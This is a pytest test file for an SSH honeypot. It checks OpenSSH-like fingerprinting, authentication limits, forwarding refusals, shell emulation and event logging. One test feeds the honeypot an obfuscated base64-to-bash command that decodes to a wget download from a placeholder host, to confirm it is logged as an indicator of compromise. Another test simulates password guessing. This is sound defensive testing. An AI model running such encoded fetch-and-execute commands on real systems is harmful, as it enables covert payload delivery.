"""SSH integration tests: a real AsyncSSH client against the honeypot on an ephemeral port."""

import asyncio
import socket
import struct
import sys

import asyncssh
import paramiko
import pytest

from mirage.config import MirageConfig
from mirage.engine.router import Engine
from mirage.persona.loader import load_persona
from mirage.ssh.commands import EchoShellFactory
from mirage.ssh.server import FingerprintError, Honeypot
from mirage.storage.events import EventLog, LogLimits
from tests.conftest import PERSONA_DIR, read_events, wait_for_event

PROMPT = "root@web-prod-02:~# "
LIMITS = LogLimits(raw_bytes=1_000_000, session_bytes=5_000_000, critical_bytes=10_000_000)
HANG_GUARD_SECONDS = 300  # fails a deadlocked test; far above any runner's slowness


@pytest.fixture(scope="session")
def host_key_dir(tmp_path_factory):
    return tmp_path_factory.mktemp("host_keys")  # generate keys once for all tests


@pytest.fixture
async def make_honeypot(tmp_path, host_key_dir):
    started = []

    async def factory(*, sshd=None, engine=False, **overrides):
        data = {
            "server": {"host": "127.0.0.1", "port": 0, "host_key_dir": str(host_key_dir)},
            "auth": {
                "credentials": [{"username": "root", "password": "toor"}],
                "fail_delay_seconds": 0.01,
                "fail_delay_jitter_seconds": 0,
                "max_tries_disconnect_delay_seconds": 0.01,
            },
            "persona": {"directory": str(PERSONA_DIR.parent), "name": "web-prod-02"},
            "logging": {"event_log": str(tmp_path / "mirage.json")},
        }
        for section, values in overrides.items():
            data.setdefault(section, {}).update(values)
        config = MirageConfig.model_validate(data)
        events = EventLog(config.logging.event_log, sensor="test", limits=LIMITS)
        await events.open()
        persona = load_persona(PERSONA_DIR)
        if sshd:
            ssh = persona.ssh
            new_sshd = ssh.sshd_config.model_copy(update=sshd)
            persona = persona.model_copy(
                update={"ssh": ssh.model_copy(update={"sshd_config": new_sshd})}
            )
        shells = (
            Engine.from_config(persona, config.limits, trap_config=config.trap)
            if engine
            else EchoShellFactory()
        )
        hp = Honeypot(config, persona, events, shells)
        try:
            await hp.start()
        except Exception:
            await events.close()
            raise
        started.append((hp, events))
        return hp, config.logging.event_log

    yield factory
    for hp, events in started:
        await hp.stop()
        await events.close()


async def connect(port, username="root", password="toor", **kw):
    options = {
        "known_hosts": None,
        "client_keys": None,
        "agent_path": None,
        "config": None,
        "password": password,
    }
    options.update(kw)
    return await asyncio.wait_for(
        asyncssh.connect("127.0.0.1", port, username=username, **options), 10
    )


async def read_until(stream, marker, *, within=5.0):
    buf = ""
    async with asyncio.timeout(within):
        while marker not in buf:
            chunk = await stream.read(4096)
            if not chunk:
                break
            buf += chunk
    return buf


def events_of(path, eventid):
    return [e for e in read_events(path) if e["eventid"] == eventid]


# --- fingerprint -------------------------------------------------------------------


def read_kexinit(port):
    """Banner + KEXINIT name-lists of the server (no key exchange)."""
    with socket.create_connection(("127.0.0.1", port), timeout=5) as sock:
        buf = b""
        while b"\n" not in buf:
            buf += sock.recv(1024)
        banner, buf = buf.split(b"\n", 1)
        sock.sendall(b"SSH-2.0-OpenSSH_10.0\r\n")
        while len(buf) < 5:
            buf += sock.recv(4096)
        length = struct.unpack(">I", buf[:4])[0]
        while len(buf) < 4 + length:
            buf += sock.recv(4096)
        body = buf[4 : 4 + length]
        payload = body[1 : length - body[0]]
        assert payload[0] == 20
        pos, lists = 17, []
        for _ in range(10):
            (n,) = struct.unpack(">I", payload[pos : pos + 4])
            lists.append(payload[pos + 4 : pos + 4 + n].decode().split(","))
            pos += 4 + n
    return banner, lists


async def test_banner_and_kexinit_match_persona(make_honeypot):
    hp, _ = await make_honeypot()
    banner, lists = await asyncio.to_thread(read_kexinit, hp.port)
    fp = hp.persona.ssh
    assert banner == b"SSH-2.0-OpenSSH_10.2p1 Ubuntu-2ubuntu3.8\r"
    kex, hostkey, enc_cs, enc_sc, mac_cs, mac_sc, cmp_cs, cmp_sc = lists[:8]
    assert kex == [*hp.plan.kex_algs, "ext-info-s", "kex-strict-s-v00@openssh.com"]
    assert hostkey == list(fp.host_key_algs)  # exactly as on ref-ubuntu
    assert enc_cs == enc_sc == list(fp.encryption_algs)
    assert mac_cs == mac_sc == list(hp.plan.mac_algs)
    assert cmp_cs == cmp_sc == list(fp.compression_algs)
    everything = ",".join(",".join(x) for x in lists) + banner.decode()
    assert "@ssh.com" not in everything  # ssh.com-specific algorithms (not @openssh.com)
    assert "asyncssh" not in everything.lower()


@pytest.mark.skipif(sys.platform != "linux", reason="liboqs/libnettle are only set up on Linux")
async def test_linux_offers_exact_persona_algorithms(make_honeypot):
    """K1 on the production platform: no algorithm may be dropped.

    Needs liboqs (sntrup761) and libnettle (umac) where ctypes can find them;
    CI builds liboqs from source (see .github/workflows/ci.yml).
    """
    hp, _ = await make_honeypot()
    assert hp.plan.dropped == {}, (
        f"algorithms missing on this host: {hp.plan.dropped} (install liboqs and libnettle)"
    )
    _, lists = await asyncio.to_thread(read_kexinit, hp.port)
    fp = hp.persona.ssh
    assert lists[0] == [*fp.kex_algs, "ext-info-s", "kex-strict-s-v00@openssh.com"]
    assert lists[6] == lists[7] == list(fp.compression_algs)
    assert lists[4] == lists[5] == list(fp.mac_algs)


async def test_strict_fingerprint_refuses_to_start_when_algorithms_missing(make_honeypot):
    if sys.platform == "linux":
        pytest.skip("all algorithms are available on the Linux CI runner")
    with pytest.raises(FingerprintError, match=r"deploy\.md"):
        await make_honeypot(server={"strict_fingerprint": True})


def _allowed_auth_methods(port):
    with socket.create_connection(("127.0.0.1", port), timeout=5) as sock:
        t = paramiko.Transport(sock)
        try:
            t.start_client(timeout=5)
            try:
                t.auth_none("root")
            except paramiko.BadAuthenticationType as exc:
                return exc.allowed_types
        finally:
            t.close()
    return None


async def test_auth_methods_like_openssh(make_honeypot):
    hp, _ = await make_honeypot()
    assert await asyncio.to_thread(_allowed_auth_methods, hp.port) == ["publickey", "password"]


# --- authentication ----------------------------------------------------------------


async def test_wrong_password_rejected_and_logged(make_honeypot):
    hp, log = await make_honeypot()
    with pytest.raises(asyncssh.PermissionDenied):
        await connect(hp.port, password="wrong")
    failed = await wait_for_event(log, "cowrie.login.failed")
    assert failed["username"] == "root"
    assert failed["password"] == "wrong"
    version = await wait_for_event(log, "cowrie.client.version")
    assert version["version"].startswith("SSH-2.0-AsyncSSH")  # the client's banner
    await wait_for_event(log, "cowrie.session.closed")


class _Guesser(asyncssh.SSHClient):
    def __init__(self):
        self.n = 0

    def password_auth_requested(self):
        self.n += 1
        return f"guess-{self.n}"


async def test_max_auth_tries_disconnects_like_openssh(make_honeypot):
    # No wall-clock budget: the server's delays are zero and the test waits on events,
    # so a slow CI runner (CPU-bound post-quantum key exchange) cannot make it fail.
    hp, log = await make_honeypot(
        auth={"fail_delay_seconds": 0, "max_tries_disconnect_delay_seconds": 0}
    )
    with pytest.raises(asyncssh.Error) as info:
        async with asyncio.timeout(HANG_GUARD_SECONDS):  # only a hang, never slowness
            await asyncssh.connect(
                "127.0.0.1",
                hp.port,
                username="admin",
                client_factory=_Guesser,
                known_hosts=None,
                client_keys=None,
                agent_path=None,
                config=None,
            )
    assert isinstance(info.value, asyncssh.DisconnectError)
    assert "Too many authentication failures" in str(info.value)
    # stop() returns once every connection has finished(): session.closed is written
    # after the last login.failed, so the log is complete without polling it.
    await hp.stop()
    eventids = [e["eventid"] for e in read_events(log)]
    assert eventids.count("cowrie.login.failed") == 6
    assert eventids[-1] == "cowrie.session.closed"


async def test_public_key_attempt_logged_and_rejected(make_honeypot):
    hp, log = await make_honeypot()
    key = asyncssh.generate_private_key("ssh-ed25519")
    with pytest.raises(asyncssh.PermissionDenied):
        await connect(hp.port, client_keys=[key], password=None)
    event = await wait_for_event(log, "mirage.auth.publickey")
    assert event["key_fingerprint"] == key.get_fingerprint("sha256")
    assert event["key_type"] == "ssh-ed25519"


# --- exec --------------------------------------------------------------------------


async def test_exec_is_logged_and_channel_closes(make_honeypot):
    hp, log = await make_honeypot()
    async with await connect(hp.port) as conn:
        result = await asyncio.wait_for(conn.run("uname -a; id", env={"LANG": "C"}), 5)
    assert result.stdout == "uname -a; id\n"
    assert result.exit_status == 0
    opened = await wait_for_event(log, "mirage.channel.open")
    assert opened["channel_type"] == "exec"
    assert opened["pty_requested"] is False
    cmd = await wait_for_event(log, "cowrie.command.input")
    assert cmd["input"] == "uname -a; id"
    assert cmd["route"] == "echo"
    assert (await wait_for_event(log, "cowrie.client.var"))["name"] == "LANG"
    await wait_for_event(log, "cowrie.login.success", username="root", password="toor")
    await wait_for_event(log, "cowrie.session.closed")


async def test_scp_upload_rejected(make_honeypot):
    hp, log = await make_honeypot()
    async with await connect(hp.port) as conn:
        result = await asyncio.wait_for(conn.run("scp -t /tmp/x.sh", encoding=None), 5)
    assert result.stdout.startswith(b"\x01scp: /tmp/x.sh: Permission denied")
    assert result.exit_status == 1
    event = await wait_for_event(log, "mirage.transfer.rejected")
    assert event["kind"] == "scp"


async def test_sftp_rejected_and_logged(make_honeypot):
    hp, log = await make_honeypot()
    async with await connect(hp.port) as conn:
        with pytest.raises((asyncssh.Error, OSError)):
            async with conn.start_sftp_client():
                pass
    event = await wait_for_event(log, "mirage.transfer.rejected")
    assert event["kind"] == "sftp"


# --- forwarding --------------------------------------------------------------------


async def test_direct_tcpip_administratively_prohibited(make_honeypot):
    # Persona: AllowTcpForwarding no -> same reply as OpenSSH (serverloop.c).
    hp, log = await make_honeypot()
    async with await connect(hp.port) as conn:
        with pytest.raises(asyncssh.ChannelOpenError) as info:
            await asyncio.wait_for(conn.open_connection("example.com", 80), 5)
    assert info.value.code == asyncssh.OPEN_ADMINISTRATIVELY_PROHIBITED
    assert info.value.reason == "open failed"
    event = await wait_for_event(log, "cowrie.direct-tcpip.request")
    assert event["dest_host"] == "example.com"
    assert event["dest_port"] == 80


async def test_direct_tcpip_never_connects_even_if_persona_allows(make_honeypot):
    hp, _ = await make_honeypot(sshd={"allow_tcp_forwarding": "yes"})
    async with await connect(hp.port) as conn:
        with pytest.raises(asyncssh.ChannelOpenError) as info:
            await asyncio.wait_for(conn.open_connection("127.0.0.1", hp.port), 5)
        assert hp.active_connections == 1  # only ours: nothing was proxied to the target
    assert info.value.code == asyncssh.OPEN_CONNECT_FAILED


async def test_permit_root_login_respected(make_honeypot):
    hp, log = await make_honeypot(sshd={"permit_root_login": "prohibit-password"})
    with pytest.raises(asyncssh.PermissionDenied):
        await connect(hp.port)  # correct password, but root may not log in with it
    await wait_for_event(log, "cowrie.login.failed", username="root")


async def test_password_authentication_no(make_honeypot):
    hp, _ = await make_honeypot(sshd={"password_authentication": "no"})
    assert await asyncio.to_thread(_allowed_auth_methods, hp.port) == ["publickey"]


async def test_remote_forward_rejected(make_honeypot):
    hp, log = await make_honeypot()
    async with await connect(hp.port) as conn:
        with pytest.raises(asyncssh.ChannelListenError):
            await asyncio.wait_for(conn.forward_remote_port("", 8080, "localhost", 80), 5)
    event = await wait_for_event(log, "mirage.request.rejected")
    assert event["kind"] == "tcpip-forward"


# --- interactive shell -------------------------------------------------------------


async def test_interactive_shell_with_pty(make_honeypot):
    hp, log = await make_honeypot()
    async with await connect(hp.port) as conn:
        proc = await conn.create_process(term_type="xterm-256color", term_size=(120, 40))
        first = await read_until(proc.stdout, PROMPT)
        assert first.endswith("\x1b[?2004h" + PROMPT)

        proc.stdin.write("echo hi\r")
        out = await read_until(proc.stdout, PROMPT)
        assert out.startswith("echo hi\r\n")  # echo of the typed line
        assert "echo hi\r\n\x1b[?2004l\r" in out  # bash: bracketed paste off after Enter

        proc.stdin.write("ab\x7fc\r")  # backspace
        out = await read_until(proc.stdout, PROMPT)
        assert "ab\b\x1b[Kc\r\n" in out

        proc.stdin.write("sleep 100\x03")  # Ctrl+C cancels the line
        out = await read_until(proc.stdout, PROMPT)
        # bytes recorded on ref-ubuntu (bash 5.3)
        assert "^C\x1b[?2004l\r\x1b[?2004h\x1b[?2004l\r\r\n" in out

        proc.stdin.write("\x1b[200~pasted\x1b[201~\r")  # bracketed paste
        out = await read_until(proc.stdout, "\x1b[?2004h" + PROMPT)
        # highlighted while pasted, then redrawn plainly on Enter (as on ref-ubuntu)
        assert out.startswith("\x1b[7mpasted\x1b[27m\r" + PROMPT + "pasted\r\n\x1b[?2004l\r")

        proc.stdin.write("exit\r")
        out = await read_until(proc.stdout, "logout")
        assert "logout" in out
        await asyncio.wait_for(proc.wait_closed(), 5)
        assert proc.exit_status == 0

    await wait_for_event(log, "cowrie.session.closed")
    inputs = [e["input"] for e in events_of(log, "cowrie.command.input")]
    assert inputs == ["echo hi", "ac", "pasted", "exit"]
    pasted = {e["input"]: e["pasted"] for e in events_of(log, "cowrie.command.input")}
    assert pasted["pasted"] is True
    assert pasted["echo hi"] is False
    opened = events_of(log, "mirage.channel.open")[0]
    assert opened["pty_requested"] is True
    assert opened["term_type"] == "xterm-256color"
    assert opened["term_size"] == [120, 40]
    raw = events_of(log, "mirage.input.raw")
    assert sum(e["backspaces"] for e in raw) == 1
    assert any(e["paste"] for e in raw)
    assert all("input" not in e for e in raw)  # timing only, never content


async def test_ctrl_d_logs_out(make_honeypot):
    hp, _ = await make_honeypot()
    async with await connect(hp.port) as conn:
        proc = await conn.create_process(term_type="xterm")
        await read_until(proc.stdout, PROMPT)
        proc.stdin.write("\x04")
        assert "logout" in await read_until(proc.stdout, "logout")
        await asyncio.wait_for(proc.wait_closed(), 5)


async def test_window_size_change_logged(make_honeypot):
    hp, log = await make_honeypot()
    async with await connect(hp.port) as conn:
        proc = await conn.create_process(term_type="xterm", term_size=(80, 24))
        await read_until(proc.stdout, PROMPT)
        proc.change_terminal_size(100, 30)
        event = await wait_for_event(log, "cowrie.client.size")
        assert (event["width"], event["height"]) == (100, 30)
        proc.stdin.write("exit\r")
        await asyncio.wait_for(proc.wait_closed(), 5)


async def test_shell_without_pty_has_no_prompt_or_echo(make_honeypot):
    hp, log = await make_honeypot()
    async with await connect(hp.port) as conn:
        proc = await conn.create_process()  # no PTY, like `echo cmds | ssh host`
        proc.stdin.write("echo one\necho two\nexit\necho never\n")
        proc.stdin.write_eof()
        out = await asyncio.wait_for(proc.stdout.read(), 5)
        await asyncio.wait_for(proc.wait_closed(), 5)
    assert out == "echo one\necho two\n"
    assert "#" not in out
    inputs = [e["input"] for e in events_of(log, "cowrie.command.input")]
    assert inputs == ["echo one", "echo two", "exit"]


async def test_shell_without_pty_runs_last_line_without_newline(make_honeypot):
    hp, _ = await make_honeypot()
    async with await connect(hp.port) as conn:
        proc = await conn.create_process()
        proc.stdin.write("id")
        proc.stdin.write_eof()
        out = await asyncio.wait_for(proc.stdout.read(), 5)
    assert out == "id\n"


# --- limits ------------------------------------------------------------------------


async def test_connection_limit(make_honeypot):
    hp, log = await make_honeypot(limits={"max_connections": 1})
    async with await connect(hp.port) as first:
        with pytest.raises((asyncssh.Error, OSError, asyncio.TimeoutError)):
            await connect(hp.port)
        assert hp.active_connections == 1
        result = await asyncio.wait_for(first.run("id"), 5)
        assert result.stdout == "id\n"
    assert len(events_of(log, "cowrie.session.connect")) == 1


async def test_idle_timeout_closes_connection(make_honeypot):
    hp, log = await make_honeypot(limits={"idle_timeout_seconds": 0.3})
    conn = await connect(hp.port)
    await asyncio.wait_for(conn.wait_closed(), 5)
    closed = await wait_for_event(log, "cowrie.session.closed")
    assert closed["duration"] < 5


async def test_engine_exec_errors_go_to_stderr_with_bash_prefix(make_honeypot):
    hp, _ = await make_honeypot(engine=True)
    async with await connect(hp.port) as conn:
        result = await asyncio.wait_for(conn.run("cd /nope; echo $?; nope"), 5)
    assert result.stdout == "1\n"
    assert result.stderr == (
        "bash: line 1: cd: /nope: No such file or directory\n"
        "bash: line 1: nope: command not found\n"
    )
    assert result.exit_status == 127


async def test_engine_interactive_prompt_follows_cwd(make_honeypot):
    hp, _ = await make_honeypot(engine=True)
    async with await connect(hp.port) as conn:
        proc = await conn.create_process(term_type="vt100", term_size=(80, 24))
        await read_until(proc.stdout, "root@web-prod-02:~# ")
        proc.stdin.write("cd /tmp\r")
        await read_until(proc.stdout, "root@web-prod-02:/tmp# ")
        proc.stdin.write("exit 4\r")
        await read_until(proc.stdout, "logout")
        await asyncio.wait_for(proc.wait_closed(), 5)
    assert proc.exit_status == 4


async def test_engine_open_quote_shows_ps2(make_honeypot):
    # ref-ubuntu bytes after Enter on an incomplete line: CR LF, paste mode off,
    # paste mode on, "> " (no PROMPT_COMMAND, no PS0 until the command is complete)
    hp, _ = await make_honeypot(engine=True)
    async with await connect(hp.port) as conn:
        proc = await conn.create_process(term_type="vt100", term_size=(80, 24))
        await read_until(proc.stdout, PROMPT)
        proc.stdin.write('echo "a\r')
        seen = await read_until(proc.stdout, "\x1b[?2004h> ")
        assert seen.endswith('echo "a\r\n\x1b[?2004l\r\x1b[?2004h> ')
        proc.stdin.write('b"\r')
        seen = await read_until(proc.stdout, PROMPT)
        assert "a\r\nb\r\n" in seen
        proc.stdin.write("exit\r")
        await asyncio.wait_for(proc.wait_closed(), 5)


async def test_engine_logs_iocs_from_exec(make_honeypot):
    hp, log = await make_honeypot(engine=True)
    async with await connect(hp.port) as conn:
        result = await asyncio.wait_for(conn.run("echo d2dldCBodHRwOi8veC95 | base64 -d | bash"), 5)
    assert result.exit_status == 4
    assert "wget: unable to resolve host address" in result.stderr
    (decoded,) = events_of(log, "mirage.ioc.decoded")
    assert decoded["decoded"] == "wget http://x/y"
    (download,) = events_of(log, "cowrie.session.file_download")
    assert (download["url"], download["outfile"]) == ("http://x/y", "/root/y")
    assert "session" in download and "src_ip" in download


async def test_engine_shell_without_pty_reports_open_quote_at_eof(make_honeypot):
    hp, _ = await make_honeypot(engine=True)
    async with await connect(hp.port) as conn:
        proc = await conn.create_process()
        proc.stdin.write("echo ok\necho 'open\n")
        proc.stdin.write_eof()
        stdout, stderr = await asyncio.wait_for(proc.communicate(), 5)
    assert stdout.endswith("ok\n")
    assert stderr == "-bash: line 2: unexpected EOF while looking for matching `''\n"
    assert proc.exit_status == 2


async def _raw_greeting(port):
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    data = await asyncio.wait_for(reader.readline(), 5)
    return reader, writer, data


async def test_max_startups_drops_like_openssh(make_honeypot):
    hp, log = await make_honeypot(sshd={"max_startups": "1"})
    _, held, banner = await _raw_greeting(hp.port)
    assert banner.startswith(b"SSH-2.0-OpenSSH_")
    assert hp.startups == 1
    reader, writer, data = await _raw_greeting(hp.port)
    assert data == b"Not allowed at this time\r\n"  # ref-ubuntu, OpenSSH 10.2
    assert await asyncio.wait_for(reader.read(), 5) == b""  # closed (FIN), no banner
    writer.close()
    held.close()
    async with asyncio.timeout(5):
        while hp.startups:  # noqa: ASYNC110 - polling server state in a test
            await asyncio.sleep(0.01)
    _, again, banner = await _raw_greeting(hp.port)
    assert banner.startswith(b"SSH-2.0-")
    again.close()
    await hp.stop()
    (dropped,) = events_of(log, "mirage.connection.dropped")
    assert dropped["counts"] == {"max_startups": 1}
    assert dropped["src_ips"] == ["127.0.0.1"]


async def test_authenticated_connections_do_not_count_as_startups(make_honeypot):
    hp, _ = await make_honeypot(sshd={"max_startups": "1"})
    async with await connect(hp.port):
        assert hp.startups == 0
        _, writer, banner = await _raw_greeting(hp.port)
        assert banner.startswith(b"SSH-2.0-")
        writer.close()


def test_max_startups_probability_matches_openssh(monkeypatch):
    from mirage.ssh import server as server_module

    hp = server_module.Honeypot.__new__(server_module.Honeypot)
    hp.persona = load_persona(PERSONA_DIR)  # 10:30:100
    draws = iter([29, 30, 64, 65])
    monkeypatch.setattr(server_module.secrets, "randbelow", lambda _n: next(draws))
    hp._startups = 9
    assert not hp.should_drop()
    hp._startups = 10  # p = 30
    assert hp.should_drop()
    assert not hp.should_drop()
    hp._startups = 55  # p = 70*45//90 + 30 = 65
    assert hp.should_drop()
    assert not hp.should_drop()
    hp._startups = 100
    assert hp.should_drop()


# --- limits per source address (M8a) -----------------------------------------------------


async def test_connection_limit_per_source_drops_like_openssh(make_honeypot):
    hp, log = await make_honeypot(limits={"max_connections_per_source": 2})
    async with await connect(hp.port), await connect(hp.port):
        reader, writer, data = await _raw_greeting(hp.port)
        assert data == b"Not allowed at this time\r\n"
        assert await asyncio.wait_for(reader.read(), 5) == b""
        writer.close()
        assert hp.active_connections == 2
        assert hp.sources.connections("127.0.0.1") == 2
        assert hp.sources.connections("192.0.2.1") == 0 and hp.refusal("192.0.2.1") is None
    async with asyncio.timeout(10):
        while hp.active_connections:  # noqa: ASYNC110 - polling server state in a test
            await asyncio.sleep(0.01)
    async with await connect(hp.port):  # the places are free again
        pass
    await hp.stop()
    assert hp.sources.connections("127.0.0.1") == 0
    (dropped,) = events_of(log, "mirage.connection.dropped")
    assert dropped["counts"] == {"max_connections_per_source": 1}
    assert dropped["src_ips"] == ["127.0.0.1"]
